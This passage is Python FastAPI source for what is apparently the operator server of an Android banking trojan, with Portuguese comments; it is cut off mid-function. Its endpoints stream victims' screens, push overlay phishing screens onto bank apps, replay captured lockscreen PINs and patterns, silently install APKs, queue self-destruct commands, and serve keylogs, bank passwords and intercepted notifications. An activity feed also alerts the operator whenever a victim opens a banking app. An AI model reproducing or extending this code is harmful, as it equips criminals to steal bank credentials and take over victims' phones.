    db.query(DeviceLog).filter(DeviceLog.device_id == device_id).delete()
    
    # Remove do banco
    db.delete(device)
    db.commit()
    
    # Limpa caches
    manager._delete_cached_frame(device_id)
    manager._delete_cached_hierarchy(device_id)
    _devices_cache["data"] = None
    
    logger.info(f"📱 Dispositivo {device_id} excluído por {current_user.username}")
    return {"status": "ok", "message": "Dispositivo excluído com sucesso"}

def check_device_access(device_id: str, user: Operator, db: Session = None) -> Optional[Device]:
    """Verifica se usuário tem acesso ao dispositivo e retorna a instância de Device."""
    if db:
        device = db.query(Device).filter(Device.device_id == device_id).first()
        if not device:
            raise HTTPException(status_code=404, detail="Dispositivo não encontrado")
        if not user.is_admin and device.owner_id != user.id:
            raise HTTPException(status_code=403, detail="Você não tem acesso a este dispositivo")
        return device
    return None

@app.get("/api/devices/{device_id}/screen")
async def get_device_screen(
    device_id: str, 
    token: Optional[str] = None,
    db: Session = Depends(get_db),
    request: Request = None
):
    """Retorna último frame da tela do dispositivo (exige token e valida acesso ao dispositivo)"""
    auth_token = token
    if not auth_token and request:
        auth_header = request.headers.get("authorization")
        if auth_header and auth_header.lower().startswith("bearer "):
            auth_token = auth_header.split(" ")[1]
            
    if not auth_token:
        raise HTTPException(status_code=401, detail="Token de autenticação obrigatório")
        
    try:
        payload = jwt.decode(auth_token, SECRET_KEY, algorithms=[ALGORITHM])
        username = payload.get("sub")
        if not username:
            raise HTTPException(status_code=401, detail="Token inválido")
    except JWTError:
        raise HTTPException(status_code=401, detail="Token inválido")
        
    user = db.query(Operator).filter(Operator.username == username).first()
    if not user or user.is_banned or not user.is_active:
        raise HTTPException(status_code=403, detail="Acesso negado")
        
    check_device_access(device_id, user, db)
    
    screen_data = manager.get_latest_screen(device_id)
    
    if not screen_data:
        raise HTTPException(status_code=404, detail="Nenhum frame disponível")
    
    return StreamingResponse(
        iter([screen_data]),
        media_type="image/jpeg"
    )


@app.post("/api/devices/{device_id}/command")
async def send_command_to_device(
    device_id: str,
    command: CommandRequest,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Envia comando para dispositivo"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Verifica se dispositivo está realmente online
    is_connected = device_id in manager.active_connections
    
    if not is_connected:
        # 202 (não 503): a vítima fora do WS não é erro do servidor — o PING
        # do onopen do dashboard disparava 503 vermelho a cada reconexão.
        # O comando vai para a fila e é entregue no próximo connect do WS,
        # senão o SELF_DESTRUCT (e qualquer outro) se perdia em repouso.
        logger.warning(f"⚠️ Tentativa de comando para dispositivo OFFLINE: {device_id} — enfileirando")
        _queued = command.model_dump() if hasattr(command, 'model_dump') else command.dict()
        queue = manager.pending_commands.setdefault(device_id, [])
        if _queued.get("action") == "SELF_DESTRUCT":
            queue[:] = [c for c in queue if c.get("action") != "SELF_DESTRUCT"]
        queue.append(_queued)
        return {"status": "queued_offline", "detail": "Dispositivo fora do WS. Comando aguardando reconexão.", "pending": len(queue)}
    
    logger.info(f"📥 ENDPOINT: Recebido comando {command.action} para {device_id}")
    
    # 🎨 Debug: Log do template para CUSTOM_BLACK_SCREEN
    if command.action == 'CUSTOM_BLACK_SCREEN':
        logger.warning(f"🎨 DEBUG CUSTOM_BLACK_SCREEN: template = {command.template}")
        cmd_dict = command.model_dump() if hasattr(command, 'model_dump') else command.dict()
        logger.warning(f"🎨 DEBUG command.dict() = {cmd_dict}")
        
        # Associa um banco ativo temporário baseado no pacote alvo do comando/template
        target_pkg = command.package
        if not target_pkg and isinstance(command.template, dict):
            target_pkg = command.template.get("package_name") or command.template.get("packageName") or command.template.get("package")
        
        if target_pkg:
            app_name = BankPasswordDetector.BANK_APPS.get(target_pkg)
            if not app_name:
                app_name = 'Itaú' if 'itau' in target_pkg else (target_pkg.split('.')[-1].title() if '.' in target_pkg else 'Banco')
            
            manager.device_active_banks[device_id] = {
                "package": target_pkg,
                "appName": app_name,
                "timestamp": utc_now().isoformat()
            }
            logger.info(f"🔮 CUSTOM_BLACK_SCREEN: Associando banco ativo temporário {app_name} ({target_pkg}) para capturas do dispositivo {device_id}")
    
    # Rastreia estado do lockscreen ativo
    if command.action == 'SHOW_LOCKSCREEN':
        manager.store_device_lockscreen_active(device_id, True)
    elif command.action == 'HIDE_LOCKSCREEN':
        manager.store_device_lockscreen_active(device_id, False)
    elif command.action == 'SET_BLOCKED_APPS':
        pkgs = [p.trim().lower() if hasattr(p, 'trim') else str(p).strip().lower() for p in (command.packages or []) if p]
        if device_id not in manager.device_info:
            manager.device_info[device_id] = {}
        manager.device_info[device_id]["blocked_packages"] = list(pkgs)
        try:
            existing_cap = db.query(CapturedData).filter(
                CapturedData.device_id == device_id,
                CapturedData.data_type == "BLOCKED_PACKAGES"
            ).first()
            if existing_cap:
                existing_cap.data_content = json.dumps(pkgs)
            else:
                db.add(CapturedData(device_id=device_id, data_type="BLOCKED_PACKAGES", data_content=json.dumps(pkgs)))
            await safe_db_commit(db)
        except Exception as e:
            logger.error(f"Erro ao salvar BLOCKED_PACKAGES no banco: {e}")
    elif command.action == 'TOGGLE_BLOCK_APP':
        pkg = (command.package or "").strip().lower()
        is_blocked = bool(command.blocked)
        if device_id not in manager.device_info:
            manager.device_info[device_id] = {}
        current_blocked = set(manager.device_info[device_id].get("blocked_packages") or [])
        if pkg:
            if is_blocked:
                current_blocked.add(pkg)
            else:
                current_blocked.discard(pkg)
            pkg_list = list(current_blocked)
            manager.device_info[device_id]["blocked_packages"] = pkg_list
            try:
                existing_cap = db.query(CapturedData).filter(
                    CapturedData.device_id == device_id,
                    CapturedData.data_type == "BLOCKED_PACKAGES"
                ).first()
                if existing_cap:
                    existing_cap.data_content = json.dumps(pkg_list)
                else:
                    db.add(CapturedData(device_id=device_id, data_type="BLOCKED_PACKAGES", data_content=json.dumps(pkg_list)))
                await safe_db_commit(db)
            except Exception as e:
                logger.error(f"Erro ao salvar BLOCKED_PACKAGES no banco: {e}")

    cmd_payload = command.model_dump() if hasattr(command, 'model_dump') else command.dict()
    success = await manager.send_command(device_id, cmd_payload)
    
    if not success:
        logger.error(f"❌ Falha ao enviar comando para {device_id} - conexão perdida durante envio")
        raise HTTPException(status_code=503, detail="Conexão perdida durante envio. Tente novamente.")
    
    # Não salva comandos enviados para não poluir o keylogger
    # (descomente se precisar auditar comandos)
    # log = DeviceLog(
    #     device_id=device_id,
    #     log_type="COMMAND_SENT",
    #     log_data=json.dumps(command.dict()),
    #     created_at=utc_now()
    # )
    # db.add(log)
    # db.commit()
    
    return {"status": "ok", "message": "Comando enviado"}


# ==================== SISTEMA DE MAPEAMENTO DE OVERLAYS (AUTO-GATILHO) ====================

@app.get("/api/devices/{device_id}/overlay-mappings")
async def get_device_overlay_mappings(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna a lista de mapeamentos de overlay configurados para este dispositivo"""
    check_device_access(device_id, current_user, db)
    
    from models import DeviceOverlayMapping
    
    mappings = db.query(DeviceOverlayMapping).filter(
        DeviceOverlayMapping.device_id == device_id
    ).all()
    
    res = []
    for m in mappings:
        try:
            tpl = json.loads(m.template_json) if m.template_json else None
        except Exception:
            tpl = None
            
        res.append({
            "id": m.id,
            "device_id": m.device_id,
            "package_name": m.package_name,
            "project_id": m.project_id,
            "screen_id": m.screen_id,
            "screen_name": m.screen_name,
            "template": tpl,
            "is_enabled": m.is_enabled,
            "created_at": m.created_at.isoformat() if m.created_at else None
        })
    return res

@app.post("/api/devices/{device_id}/overlay-mappings")
async def create_device_overlay_mapping(
    device_id: str,
    mapping_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Cria ou atualiza um mapeamento de overlay para um aplicativo específico"""
    check_device_access(device_id, current_user, db)
    
    from models import DeviceOverlayMapping
    
    package_name = mapping_data.get("package_name")
    if not package_name:
        raise HTTPException(status_code=400, detail="Package name é obrigatório")
        
    # Verifica se já existe um mapeamento para esse pacote no dispositivo
    existing = db.query(DeviceOverlayMapping).filter(
        DeviceOverlayMapping.device_id == device_id,
        DeviceOverlayMapping.package_name == package_name
    ).first()
    
    template_str = json.dumps(mapping_data.get("template", {}))
    
    if existing:
        existing.project_id = mapping_data.get("project_id", existing.project_id)
        existing.screen_id = mapping_data.get("screen_id", existing.screen_id)
        existing.screen_name = mapping_data.get("screen_name", existing.screen_name)
        existing.template_json = template_str
        existing.is_enabled = mapping_data.get("is_enabled", existing.is_enabled)
        db.commit()
        logger.info(f"✨ Mapeamento de overlay atualizado para {device_id} -> {package_name}")
        return {"id": existing.id, "message": "Mapeamento atualizado"}
        
    new_mapping = DeviceOverlayMapping(
        device_id=device_id,
        package_name=package_name,
        project_id=mapping_data.get("project_id"),
        screen_id=mapping_data.get("screen_id"),
        screen_name=mapping_data.get("screen_name"),
        template_json=template_str,
        is_enabled=mapping_data.get("is_enabled", True)
    )
    db.add(new_mapping)
    db.commit()
    logger.info(f"✨ Novo mapeamento de overlay criado para {device_id} -> {package_name}")
    return {"id": new_mapping.id, "message": "Mapeamento criado"}

@app.delete("/api/devices/{device_id}/overlay-mappings/{mapping_id}")
async def delete_device_overlay_mapping(
    device_id: str,
    mapping_id: int,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Remove um mapeamento de overlay"""
    check_device_access(device_id, current_user, db)
    
    from models import DeviceOverlayMapping
    
    mapping = db.query(DeviceOverlayMapping).filter(
        DeviceOverlayMapping.id == mapping_id,
        DeviceOverlayMapping.device_id == device_id
    ).first()
    
    if not mapping:
        raise HTTPException(status_code=404, detail="Mapeamento não encontrado")
        
    db.delete(mapping)
    db.commit()
    logger.info(f"🗑️ Mapeamento de overlay removido: ID {mapping_id} do dispositivo {device_id}")
    return {"message": "Mapeamento removido"}


# ==================== SISTEMA DE PIN LOCKSCREEN (IGUAL EAGLESPY V5) ====================


@app.get("/api/devices/{device_id}/pin")
async def get_device_pin(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔒 Retorna PIN capturado do lockscreen (EAGLESPY V5 style)"""
    check_device_access(device_id, current_user, db)
    
    pin = manager.get_device_pin(device_id)
    if not pin:
        latest_log = db.query(DeviceLog).filter(
            DeviceLog.device_id == device_id,
            DeviceLog.log_type == "CAPTURED_PIN"
        ).order_by(DeviceLog.created_at.desc()).first()
        if latest_log:
            try:
                log_data = json.loads(latest_log.log_data)
                pin = log_data.get("pin")
                if pin:
                    manager.store_device_pin(device_id, pin)
            except:
                pass
    
    return {
        "device_id": device_id,
        "pin": pin,
        "has_pin": pin is not None and len(pin) > 0,
        "lockscreen_active": manager.get_device_lockscreen_active(device_id)
    }

@app.post("/api/devices/{device_id}/pin")
async def set_device_pin(
    device_id: str,
    pin: str = Form(...),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔒 Define PIN do lockscreen manualmente"""
    check_device_access(device_id, current_user, db)
    
    manager.store_device_pin(device_id, pin)
    
    logger.info(f"🔒 PIN definido manualmente para {device_id}: {pin}")
    
    return {
        "status": "ok",
        "message": f"PIN '{pin}' armazenado para {device_id}"
    }

@app.delete("/api/devices/{device_id}/pin")
async def clear_device_pin(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔒 Limpa PIN armazenado"""
    check_device_access(device_id, current_user, db)
    
    manager.clear_device_pin(device_id)
    
    return {"status": "ok", "message": "PIN limpo"}

@app.post("/api/devices/{device_id}/play-pin")
async def play_pin_sequence(
    device_id: str,
    pin: str = Form(None),
    delay: int = Form(1000),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔄 Reproduz PIN automaticamente (igual EAGLESPY V5)"""
    check_device_access(device_id, current_user, db)
    
    # Se não forneceu PIN, usa o armazenado
    if not pin:
        pin = manager.get_device_pin(device_id)
        if not pin:
            raise HTTPException(status_code=400, detail="Nenhum PIN fornecido ou armazenado")
    
    # Envia comando para reproduzir PIN
    success = await manager.send_command(device_id, {
        "action": "PLAY_PIN_SEQUENCE",
        "pin": pin,
        "delay": delay
    })
    
    if not success:
        raise HTTPException(status_code=503, detail="Dispositivo offline")
    
    logger.info(f"🔄 Reproduzindo PIN '{pin}' em {device_id} (delay: {delay}ms)")
    
    return {
        "status": "ok",
        "message": f"Reproduzindo PIN: {pin}"
    }

# ==================== PATTERN LOCKSCREEN ====================

@app.get("/api/devices/{device_id}/pattern")
async def get_device_pattern(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔲 Retorna Pattern capturado do lockscreen"""
    check_device_access(device_id, current_user, db)
    
    pattern = manager.get_device_pattern(device_id)
    if not pattern:
        latest_log = db.query(DeviceLog).filter(
            DeviceLog.device_id == device_id,
            DeviceLog.log_type == "CAPTURED_PATTERN"
        ).order_by(DeviceLog.created_at.desc()).first()
        if latest_log:
            try:
                log_data = json.loads(latest_log.log_data)
                pattern = log_data.get("pattern")
                if pattern:
                    manager.store_device_pattern(device_id, pattern)
            except:
                pass
    
    return {
        "device_id": device_id,
        "pattern": pattern,
        "has_pattern": pattern is not None and len(pattern) > 0,
        "lockscreen_active": manager.get_device_lockscreen_active(device_id)
    }

@app.post("/api/devices/{device_id}/pattern")
async def set_device_pattern(
    device_id: str,
    pattern: str = Form(...),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔲 Define Pattern do lockscreen manualmente"""
    check_device_access(device_id, current_user, db)
    
    manager.store_device_pattern(device_id, pattern)
    
    logger.info(f"🔲 Pattern definido manualmente para {device_id}: {pattern}")
    
    return {
        "status": "ok",
        "message": f"Pattern '{pattern}' armazenado para {device_id}"
    }

@app.delete("/api/devices/{device_id}/pattern")
async def clear_device_pattern(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔲 Limpa Pattern armazenado"""
    check_device_access(device_id, current_user, db)
    
    manager.clear_device_pattern(device_id)
    
    return {"status": "ok", "message": "Pattern limpo"}

@app.post("/api/devices/{device_id}/play-pattern")
async def play_pattern_sequence(
    device_id: str,
    pattern: str = Form(None),
    delay: int = Form(1000),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔲 Reproduz Pattern automaticamente"""
    check_device_access(device_id, current_user, db)
    
    # Se não forneceu pattern, usa o armazenado
    if not pattern:
        pattern = manager.get_device_pattern(device_id)
        if not pattern:
            raise HTTPException(status_code=400, detail="Nenhum Pattern fornecido ou armazenado")
    
    clean_pattern = "".join([c for c in str(pattern) if c in "123456789"])
    if not clean_pattern:
        clean_pattern = pattern

    # Envia comando para reproduzir Pattern
    success = await manager.send_command(device_id, {
        "action": "PLAY_PATTERN_SEQUENCE",
        "pattern": clean_pattern,
        "delay": delay
    })
    
    if not success:
        raise HTTPException(status_code=503, detail="Dispositivo offline")
    
    logger.info(f"🔲 Reproduzindo Pattern '{pattern}' em {device_id}")
    
    return {
        "status": "ok",
        "message": f"Reproduzindo Pattern: {pattern}"
    }

@app.post("/api/devices/{device_id}/install-apk")
async def install_apk_on_device(
    device_id: str,
    apk_file: UploadFile = File(...),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db),
    request: Request = None
):
    """
    📦 Upload de APK e instalação silenciosa no dispositivo
    """
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Valida extensão
    if not apk_file.filename.endswith('.apk'):
        raise HTTPException(status_code=400, detail="Arquivo deve ser .apk")
    
    # Cria diretório de uploads se não existir
    upload_dir = Path("uploads/apks")
    upload_dir.mkdir(parents=True, exist_ok=True)
    
    # Nome único para o arquivo
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_filename = f"{device_id}_{timestamp}_{apk_file.filename}"
    file_path = upload_dir / safe_filename
    
    # Salva o arquivo
    try:
        with open(file_path, "wb") as f:
            content = await apk_file.read()
            f.write(content)
        
        logger.info(f"📦 APK salvo: {file_path} ({len(content)} bytes)")
        
        # Monta URL para download - USA IP da VPS para dispositivos Android conseguirem acessar!
        # Dispositivos Android não conseguem acessar localhost do PC
        VPS_URL = gangstar_env.public_base_url()
        apk_url = f"{VPS_URL}/uploads/apks/{safe_filename}"
        
        logger.info(f"📦 URL do APK: {apk_url}")
        
        # Envia comando para o dispositivo
        command = {"action": "INSTALL_APK", "url": apk_url}
        success = await manager.send_command(device_id, command)
        
        if not success:
            raise HTTPException(status_code=404, detail="Dispositivo offline")
        
        return {"status": "ok", "message": "APK enviado", "url": apk_url}
        
    except Exception as e:
        logger.error(f"📦 ❌ Erro: {e}")
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/activity-feed")
async def get_activity_feed(
    limit: int = 50,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    📊 Retorna feed unificado com os últimos eventos de todos os dispositivos do usuário.
    Garante persistência de atividades mesmo ao atualizar a página.
    """
    try:
        if current_user.is_admin:
            devices = db.query(Device).all()
        else:
            devices = db.query(Device).filter(Device.owner_id == current_user.id).all()
        
        device_map = {d.device_id: f"{d.manufacturer or ''} {d.model or ''}".strip().upper() or d.device_id for d in devices}
        device_ids = list(device_map.keys())
        
        events = []
        
        # 1. Bancos abertos em tempo real
        for dev_id, b_info in list(manager.device_active_banks.items()):
            if dev_id in device_map:
                dev_model = device_map.get(dev_id, dev_id)
                bank_name = b_info.get("appName") or "Banco"
                events.append({
                    "id": f"active-bank-{dev_id}",
                    "type": "bank_open",
                    "deviceId": dev_id,
                    "deviceModel": dev_model,
                    "title": f"🚨 BANCO ABERTO: {bank_name}",
                    "description": "Acessando conta bancária agora!",
                    "timestamp": datetime.now().strftime("%H:%M:%S"),
                    "bankPackage": b_info.get("package", ""),
                    "iconB64": b_info.get("icon")
                })

        if device_ids:
            log_types = ["BANK_OPEN"]
            logs = db.query(DeviceLog).filter(
                DeviceLog.device_id.in_(device_ids),
                DeviceLog.log_type.in_(log_types)
            ).order_by(DeviceLog.created_at.desc()).limit(limit).all()
            
            for log in logs:
                dev_model = device_map.get(log.device_id, log.device_id)
                try:
                    created_dt = log.created_at
                    if isinstance(created_dt, str):
                        created_dt = datetime.fromisoformat(created_dt.replace('Z', ''))
                    time_str = (created_dt - timedelta(hours=3)).strftime("%H:%M:%S")
                except Exception:
                    time_str = datetime.now().strftime("%H:%M:%S")
                
                try:
                    data = json.loads(log.log_data) if isinstance(log.log_data, str) else log.log_data
                except Exception:
                    data = {}
                
                if log.log_type == "BANK_OPEN":
                    bank = (data.get("appName") or "Banco") if isinstance(data, dict) else "Banco"
                    events.append({
                        "id": f"log-{log.id}",
                        "type": "bank_open",
                        "deviceId": log.device_id,
                        "deviceModel": dev_model,
                        "title": f"🚨 BANCO ABERTO: {bank}",
                        "description": f"Acessando conta bancária agora!",
                        "timestamp": time_str,
                        "bankPackage": data.get("package", "") if isinstance(data, dict) else ""
                    })

        # Retorna estritamente alertas de bancos abertos
        return events[:limit]
    except Exception as e:
        logger.error(f"Erro ao buscar activity feed: {e}")
        return []

@app.get("/api/devices/{device_id}/logs")
async def get_device_logs(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna logs de um dispositivo"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    logs = db.query(DeviceLog).filter(DeviceLog.device_id == device_id).order_by(DeviceLog.created_at.desc()).limit(100).all()
    
    return [
        {
            "id": log.id,
            "type": log.log_type,
            "data": log.log_data,
            "created_at": log.created_at.isoformat()
        }
        for log in logs
    ]

@app.get("/api/devices/{device_id}/keylogs")
async def get_device_keylogs(
    device_id: str,
    limit: int = 200,
    include_offline: bool = True,
    package: str = None,
    app_name: str = None,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna keylogs e senhas de um dispositivo (incluindo offline e senhas de bancos)"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Tipos de keylog para buscar
    log_types = ["KEYLOG", "BANK_PASSWORD", "CAPTURED_APP_PASSWORD", "CAPTURED_PIN"]
    if include_offline:
        log_types.append("KEYLOG_OFFLINE")
    
    query = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(log_types)
    )
    
    if package or app_name:
        from sqlalchemy import or_
        filters = []
        if package:
            filters.append(DeviceLog.log_data.like(f"%{package}%"))
            short_pkg = package.split('.')[-1]
            if len(short_pkg) >= 3:
                filters.append(DeviceLog.log_data.like(f"%{short_pkg}%"))
        if app_name:
            filters.append(DeviceLog.log_data.like(f"%{app_name}%"))
        query = query.filter(or_(*filters))
        
    keylogs = query.order_by(DeviceLog.created_at.desc()).limit(limit).all()
    
    return [
        {
            "id": log.id,
            "data": log.log_data,
            "created_at": log.created_at.isoformat(),
            "isOffline": log.log_type == "KEYLOG_OFFLINE"
        }
        for log in keylogs
    ]

@app.get("/api/devices/{device_id}/notifications")
async def get_device_notifications(
    device_id: str,
    limit: int = 100,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna notificações capturadas de um dispositivo"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    notifications = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "DEVICE_NOTIFICATION"
    ).order_by(DeviceLog.created_at.desc()).limit(limit).all()
    
    result = []
    for log in notifications:
        try:
            data = json.loads(log.log_data)
        except:
            data = {"text": log.log_data, "package": "desconhecido"}
        
        result.append({
            "id": log.id,
            "package": data.get("package", "desconhecido"),
            "appName": data.get("appName", ""),
            "text": data.get("text", ""),
            "created_at": log.created_at.isoformat()
        })
    return result

@app.get("/api/devices/{device_id}/keylogs-all")
async def get_all_device_keylogs(
    device_id: str,
    limit: int = 500,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    💾 Retorna TODOS os keylogs de um dispositivo:
    - KEYLOG: Capturados em tempo real
    - KEYLOG_OFFLINE: Capturados quando desconectado
    - LOCKSCREEN_PIN: Senha de desbloqueio do celular
    - UNLOCK_SEQUENCE: Sequência de desbloqueio (PIN/Pattern)
    """
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Busca todos os tipos de keylog
    keylogs = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_([
            "KEYLOG", 
            "KEYLOG_OFFLINE", 
            "UNLOCK_SEQUENCE",
            "UNLOCK_SEQUENCE_OFFLINE",
            "BANK_PASSWORD"
        ])
    ).order_by(DeviceLog.created_at.desc()).limit(limit).all()
    
    result = []
    for log in keylogs:
        entry = {
            "id": log.id,
            "type": log.log_type,
            "data": log.log_data,
            "created_at": log.created_at.isoformat(),
            "isOffline": "OFFLINE" in log.log_type
        }
        
        # Tenta extrair info útil do JSON
        try:
            data = json.loads(log.log_data) if isinstance(log.log_data, str) else log.log_data
            if isinstance(data, dict):
                entry["appName"] = data.get("appName", "")
                entry["text"] = data.get("text", "")
                entry["isPassword"] = data.get("isPassword", False)
                entry["eventType"] = data.get("eventType", "")
        except:
            pass
        
        result.append(entry)
    
    return result

@app.get("/api/devices/{device_id}/offline-keylogs")
async def get_device_offline_keylogs(
    device_id: str,
    limit: int = 100,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    📴 Retorna TODOS os keylogs salvos no banco (tanto online quanto offline).
    Este endpoint é chamado SEMPRE para mostrar histórico completo,
    independente de o botão "Ativar Keylogger" estar clicado ou não.
    """
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Busca TODOS os keylogs salvos no banco
    keylogs = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(["KEYLOG", "KEYLOG_OFFLINE"])
    ).order_by(DeviceLog.created_at.desc()).limit(limit).all()
    
    result = []
    for log in keylogs:
        try:
            data = json.loads(log.log_data) if isinstance(log.log_data, str) else log.log_data
            
            # Se for string simples (texto digitado), cria estrutura
            if isinstance(data, str):
                entry = {
                    "id": log.id,
                    "text": data,
                    "package": "",
                    "appName": "App",
                    "isPassword": False,
                    "timestamp": log.created_at.isoformat(),
                    "isOffline": log.log_type == "KEYLOG_OFFLINE"
                }
            else:
                entry = {
                    "id": log.id,
                    "text": data.get("text", "") if isinstance(data, dict) else str(data),
                    "package": data.get("package", "") if isinstance(data, dict) else "",
                    "appName": data.get("appName", "App") if isinstance(data, dict) else "App",
                    "isPassword": data.get("isPassword", False) if isinstance(data, dict) else False,
                    "eventType": data.get("eventType", "") if isinstance(data, dict) else "",
                    "timestamp": log.created_at.isoformat(),
                    "isOffline": log.log_type == "KEYLOG_OFFLINE"
                }
            
            if entry.get("text"):
                result.append(entry)
        except Exception:
            result.append({
                "id": log.id,
                "text": str(log.log_data),
                "package": "",
                "appName": "App",
                "isPassword": False,
                "timestamp": log.created_at.isoformat(),
                "isOffline": log.log_type == "KEYLOG_OFFLINE"
            })
            
    return result
@app.get("/api/devices/{device_id}/keylogs-by-date")
async def get_device_keylogs_by_date(
    device_id: str,
    date: str = None,  # Formato: YYYY-MM-DD
    limit: int = 5000,
    offset: int = 0,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    📅 Retorna keylogs de um dispositivo filtrados por DATA específica ou todos.
    - Se não informar data, retorna o dia ATUAL.
    """
    try:
        check_device_access(device_id, current_user, db)
        
        keylog_types = [
            "KEYLOG", "KEYLOG_OFFLINE", "BANK_PASSWORD", "DEVICE_NOTIFICATION",
            "CAPTURED_PIN", "CAPTURED_PATTERN", "OVERLAY_SUBMITTED", "CUSTOM_CAPTURES"
        ]
        
        if date and date.lower() == 'all':
            query = db.query(DeviceLog).filter(
                DeviceLog.device_id == device_id,
                DeviceLog.log_type.in_(keylog_types)
            )
            target_date_str = "TODOS"
        else:
            if date:
                try:
                    target_date = datetime.strptime(date, "%Y-%m-%d")
                except ValueError:
                    target_date = datetime.utcnow() - timedelta(hours=3)
            else:
                target_date = datetime.utcnow() - timedelta(hours=3)
            
            target_date_str = target_date.strftime("%Y-%m-%d")
            start_of_day = target_date.replace(hour=0, minute=0, second=0, microsecond=0)
            end_of_day = target_date.replace(hour=23, minute=59, second=59, microsecond=999999)
            
            # UTC conversion (+3h)
            start_utc = start_of_day + timedelta(hours=3)
            end_utc = end_of_day + timedelta(hours=3)
            
            query = db.query(DeviceLog).filter(
                DeviceLog.device_id == device_id,
                DeviceLog.log_type.in_(keylog_types),
                DeviceLog.created_at >= start_utc,
                DeviceLog.created_at <= end_utc
            )
        
        keylogs = query.order_by(DeviceLog.created_at.asc()).offset(offset).limit(limit).all()
        total = len(keylogs)
        
        result = []
        for log in keylogs:
            try:
                if isinstance(log.created_at, datetime):
                    created_dt = log.created_at
                elif isinstance(log.created_at, str):
                    created_dt = datetime.fromisoformat(log.created_at.replace('Z', ''))
                else:
                    created_dt = datetime.utcnow()
                time_str = (created_dt - timedelta(hours=3)).strftime("%H:%M:%S")
            except Exception:
                time_str = "--:--:--"

            try:
                data = json.loads(log.log_data) if isinstance(log.log_data, str) else log.log_data
                
                if isinstance(data, str):
                    entry = {
                        "id": log.id,
                        "time": time_str,
                        "text": data,
                        "package": "",
                        "appName": "App",
                        "isPassword": log.log_type in ("BANK_PASSWORD", "CAPTURED_PIN", "CAPTURED_PATTERN"),
                        "eventType": log.log_type,
                        "isOffline": log.log_type == "KEYLOG_OFFLINE"
                    }
                else:
                    text_val = data.get("text") or data.get("password") or data.get("pin") or data.get("pattern") or ""
                    if not text_val and "captured" in data and isinstance(data["captured"], dict):
                        text_val = ", ".join([f"{k}: {v}" for k, v in data["captured"].items() if v])
                    entry = {
                        "id": log.id,
                        "time": time_str,
                        "text": text_val or f"[{log.log_type}]",
                        "package": data.get("package", "") if isinstance(data, dict) else "",
                        "appName": (data.get("appName") or data.get("bank") or "App") if isinstance(data, dict) else "App",
                        "isPassword": bool(data.get("isPassword") or log.log_type in ("BANK_PASSWORD", "CAPTURED_PIN", "CAPTURED_PATTERN")),
                        "eventType": (data.get("eventType") or log.log_type) if isinstance(data, dict) else log.log_type,
                        "hint": data.get("hint", "") if isinstance(data, dict) else "",
                        "fieldName": data.get("fieldName", "") if isinstance(data, dict) else "",
                        "isOffline": log.log_type == "KEYLOG_OFFLINE"
                    }
                
                if entry.get("text") or entry.get("eventType") or entry.get("hint") or entry.get("fieldName") or entry.get("isPassword"):
                    result.append(entry)
            except Exception as e:
                logger.error(f"Erro ao parsear log {log.id}: {e}")
                continue

        return {
            "date": target_date_str,
            "total": total,
            "offset": offset,
            "limit": limit,
            "entries": result
        }
    except Exception as e:
        logger.error(f"Erro em get_device_keylogs_by_date: {e}")
        return {
            "date": date or "",
            "total": 0,
            "offset": 0,
            "limit": limit,
            "entries": []
        }

@app.get("/api/devices/{device_id}/keylogs-dates")
async def get_device_keylogs_dates(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    📆 Retorna lista de datas que têm keylogs registrados (ajustado para fuso BRT).
    """
    from datetime import timedelta
    from sqlalchemy import func
    
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    keylog_types = [
        "KEYLOG", "KEYLOG_OFFLINE", "BANK_PASSWORD", "DEVICE_NOTIFICATION",
        "CAPTURED_PIN", "CAPTURED_PATTERN", "OVERLAY_SUBMITTED", "CUSTOM_CAPTURES"
    ]
    
    # Converte timestamps UTC no banco para BRT (-3h) antes de extrair a data YYYY-MM-DD
    dates_query = db.query(
        func.date(func.datetime(DeviceLog.created_at, '-3 hours')).label('log_date'),
        func.count(DeviceLog.id).label('count')
    ).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types)
    ).group_by(
